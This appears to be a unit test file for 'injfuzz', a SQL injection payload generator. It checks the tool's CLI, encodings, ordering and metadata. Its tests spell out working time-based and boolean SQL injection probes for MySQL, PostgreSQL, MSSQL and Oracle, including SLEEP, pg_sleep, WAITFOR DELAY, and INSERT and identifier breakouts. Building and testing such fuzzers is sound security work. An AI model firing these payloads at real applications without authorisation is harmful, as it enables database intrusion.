"""Unit tests for injfuzz (standard library unittest only).

Run with:  python -m unittest discover -s tests
The src/ layout is added to sys.path below so tests run without installation.
"""

import io
import json
import os
import sys
import tempfile
import unittest
from contextlib import redirect_stdout

_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(_ROOT, "src"))

from injfuzz.cli import main  # noqa: E402
from injfuzz.core.models import GenRequest  # noqa: E402
from injfuzz.engines.sqli.engine import SqliEngine  # noqa: E402


def gen(db, context, technique="auto", delay=5, aggressive="normal", encoding="raw",
        columns=None):
    """Helper: run the engine directly and return the list of payload strings."""
    engine = SqliEngine()
    request = GenRequest(
        engine="sqli", dbs=db.split(","), contexts=context.split(","),
        technique=technique, delay=delay, aggressive=aggressive, encoding=encoding,
        columns=columns)
    result = engine.generate(request)
    return [p.text for p in result.payloads], result


class CliTests(unittest.TestCase):
    def _run(self, argv):
        buf = io.StringIO()
        with redirect_stdout(buf):
            code = main(argv)
        return code, buf.getvalue()

    def test_cli_runs_and_help(self):
        code, _ = self._run([])
        self.assertEqual(code, 1)  # no subcommand -> prints help, exits 1

    def test_list_dbs(self):
        code, out = self._run(["--list-dbs"])
        self.assertEqual(code, 0)
        self.assertIn("mysql", out)
        self.assertIn("unknown", out)

    def test_list_contexts(self):
        code, out = self._run(["--list-contexts"])
        self.assertEqual(code, 0)
        self.assertIn("where_string", out)
        self.assertIn("order_by_expr", out)

    def test_list_techniques(self):
        code, out = self._run(["--list-techniques"])
        self.assertEqual(code, 0)
        self.assertIn("auto", out)
        self.assertIn("time", out)

    def test_generate_writes_all_files(self):
        with tempfile.TemporaryDirectory() as d:
            out_path = os.path.join(d, "payloads.txt")
            code, _ = self._run(
                ["sqli", "--db", "mysql", "--context", "where_string", "--out", out_path])
            self.assertEqual(code, 0)
            self.assertTrue(os.path.exists(out_path))
            self.assertTrue(os.path.exists(os.path.join(d, "notes.md")))
            self.assertTrue(os.path.exists(os.path.join(d, "metadata.json")))

    def test_no_notes_no_metadata(self):
        with tempfile.TemporaryDirectory() as d:
            out_path = os.path.join(d, "p.txt")
            self._run(["sqli", "--db", "mysql", "--context", "where_string",
                       "--out", out_path, "--no-notes", "--no-metadata"])
            self.assertFalse(os.path.exists(os.path.join(d, "notes.md")))
            self.assertFalse(os.path.exists(os.path.join(d, "metadata.json")))

    def test_invalid_db_errors(self):
        with self.assertRaises(SystemExit):
            self._run(["sqli", "--db", "nopesql", "--context", "where_string",
                       "--out", "x.txt"])


class MysqlTests(unittest.TestCase):
    def test_where_string_time_and_boolean(self):
        payloads, _ = gen("mysql", "where_string")
        for expected in ["' OR SLEEP(5)-- -", "' AND SLEEP(5)-- -",
                         "' OR IF(1=1,SLEEP(5),0)-- -", "' OR 1=1-- -", "' OR 1=2-- -"]:
            self.assertIn(expected, payloads)

    def test_delay_substitution(self):
        payloads, _ = gen("mysql", "where_string", delay=9)
        self.assertIn("' OR SLEEP(9)-- -", payloads)
        self.assertNotIn("' OR SLEEP(5)-- -", payloads)


class PostgresTests(unittest.TestCase):
    def test_order_by_expr_pg_sleep_and_sort_diff(self):
        payloads, _ = gen("postgres", "order_by_expr")
        for expected in ["(SELECT 1 FROM pg_sleep(5))-- -",
                         "1,(SELECT 1 FROM pg_sleep(5))-- -",
                         "CASE WHEN 1=1 THEN (SELECT 1 FROM pg_sleep(5)) ELSE 1 END-- -",
                         "1 ASC-- -", "1 DESC-- -"]:
            self.assertIn(expected, payloads)


class MssqlTests(unittest.TestCase):
    def test_stacked_query_waitfor(self):
        payloads, _ = gen("mssql", "stacked_query")
        self.assertIn("'; WAITFOR DELAY '0:0:5'-- -", payloads)
        self.assertIn("1; WAITFOR DELAY '0:0:5'-- -", payloads)

    def test_where_string_has_no_inline_waitfor(self):
        # Regression guard: WAITFOR is a statement, not an expression.
        payloads, _ = gen("mssql", "where_string")
        for payload in payloads:
            self.assertNotIn("OR WAITFOR", payload.upper())
            self.assertNotIn("AND WAITFOR", payload.upper())

    def test_where_string_uses_heavy_query_inline(self):
        payloads, _ = gen("mssql", "where_string")
        self.assertTrue(any("sysusers" in p for p in payloads),
                        "MSSQL inline timing should use the sysusers heavy query")


class OrderByDirectionTests(unittest.TestCase):
    def test_auto_includes_sort_diff_not_only_time(self):
        payloads, result = gen("unknown", "order_by_direction")
        for token in ["ASC", "DESC", "ASC NULLS FIRST", "DESC NULLS LAST"]:
            self.assertIn(token, payloads)
        self.assertTrue(any(p.startswith("ASC, ") for p in payloads))
        self.assertTrue(any(p.startswith("DESC, ") for p in payloads))
        # Not time-only: sort-diff fallbacks must be present.
        self.assertGreater(result.fallback_payload_count, 0)


class IdentifierTests(unittest.TestCase):
    def test_identifier_column_syntax_and_breakout(self):
        payloads, _ = gen("mysql", "identifier_column")
        for probe in ["'", '"', "`"]:
            self.assertIn(probe, payloads)
        self.assertTrue(any("`)" in p and "OR" in p for p in payloads),
                        "expected an identifier breakout probe")


class UnknownDbTests(unittest.TestCase):
    def test_unknown_includes_multiple_families(self):
        payloads, _ = gen("unknown", "where_string")
        self.assertTrue(any("SLEEP(5)" in p for p in payloads))            # mysql
        self.assertTrue(any("PG_SLEEP(5)" in p for p in payloads))         # postgres
        self.assertTrue(any("DBMS_PIPE.RECEIVE_MESSAGE" in p for p in payloads))  # oracle


class InsertValueTests(unittest.TestCase):
    def test_insert_string_sprays_shapes(self):
        payloads, _ = gen("mysql", "insert_value_string")
        # inline concat (shape-independent)
        self.assertIn("'||(SLEEP(5))||'", payloads)
        # column-completion (delay grafted as a following value)
        self.assertIn("',(SLEEP(5)))-- -", payloads)
        # bare breakout — valid when injecting the last value
        self.assertIn("')-- -", payloads)

    def test_insert_fillers_are_type_agnostic(self):
        # Fillers must be NULL/'' only — never bare integer literals.
        payloads, _ = gen("mysql", "insert_value_string", aggressive="exhaustive")
        self.assertIn("',NULL,(SLEEP(5)))-- -", payloads)
        self.assertIn("','',(SLEEP(5)))-- -", payloads)
        self.assertNotIn("',1,(SLEEP(5)))-- -", payloads)

    def test_columns_sweeps_one_to_n(self):
        # --columns 4 must include a 3-filler completion (4 trailing values).
        payloads, _ = gen("mysql", "insert_value_string", columns=4)
        self.assertIn("',NULL,NULL,NULL,(SLEEP(5)))-- -", payloads)
        # default (no --columns) does not reach that depth.
        shallow, _ = gen("mysql", "insert_value_string")
        self.assertNotIn("',NULL,NULL,NULL,(SLEEP(5)))-- -", shallow)

    def test_insert_string_no_unclosed_or_paren(self):
        # The old WHERE-shaped `' OR SLEEP(5)-- -` left an unclosed '(' in INSERT.
        payloads, _ = gen("mysql", "insert_value_string")
        self.assertNotIn("' OR SLEEP(5)-- -", payloads)

    def test_insert_numeric_inline_value(self):
        payloads, _ = gen("postgres", "insert_value_numeric")
        # A bracketed expression is itself a valid value, shape-independent.
        self.assertTrue(any(p.startswith("((SELECT 1337 FROM PG_SLEEP(5)))") or
                            p == "((SELECT 1337 FROM PG_SLEEP(5)))" for p in payloads))


class EncodingTests(unittest.TestCase):
    def test_urlencode(self):
        payloads, _ = gen("mysql", "where_string", encoding="urlencode")
        self.assertIn("%27%20OR%20SLEEP%285%29--%20-", payloads)  # ' OR SLEEP(5)-- -

    def test_json_escape(self):
        payloads, _ = gen("mysql", "where_string", encoding="json-escape")
        # Double quotes get escaped; ' OR ... stays but " breakouts become \"
        self.assertTrue(any(r'\"' in p for p in payloads))

    def test_all_encodings_includes_raw(self):
        payloads, _ = gen("mysql", "where_string", encoding="all")
        self.assertIn("' OR SLEEP(5)-- -", payloads)
        self.assertIn("%27%20OR%20SLEEP%285%29--%20-", payloads)


class DedupTests(unittest.TestCase):
    def test_dedup_preserves_order_and_uniqueness(self):
        payloads, _ = gen("mysql,mysql", "where_string")  # duplicate db on purpose
        self.assertEqual(len(payloads), len(set(payloads)), "payloads must be unique")

    def test_time_payloads_sorted_first(self):
        payloads, result = gen("mysql", "where_string")
        first_non_time = next(i for i, p in enumerate(result.payloads) if not p.time_based)
        last_time = max(i for i, p in enumerate(result.payloads) if p.time_based)
        self.assertLess(last_time, first_non_time, "time payloads should come first")


class MetadataTests(unittest.TestCase):
    def test_metadata_is_valid_json_with_counts(self):
        with tempfile.TemporaryDirectory() as d:
            out_path = os.path.join(d, "p.txt")
            buf = io.StringIO()
            with redirect_stdout(buf):
                main(["sqli", "--db", "mysql", "--context", "where_string", "--out", out_path])
            with open(os.path.join(d, "metadata.json")) as handle:
                data = json.load(handle)
            self.assertEqual(data["tool"], "injfuzz")
            self.assertEqual(data["dbms"], ["mysql"])
            self.assertEqual(
                data["payload_count"],
                data["time_payload_count"] + data["fallback_payload_count"])
            self.assertGreater(data["time_payload_count"], 0)


if __name__ == "__main__":
    unittest.main()
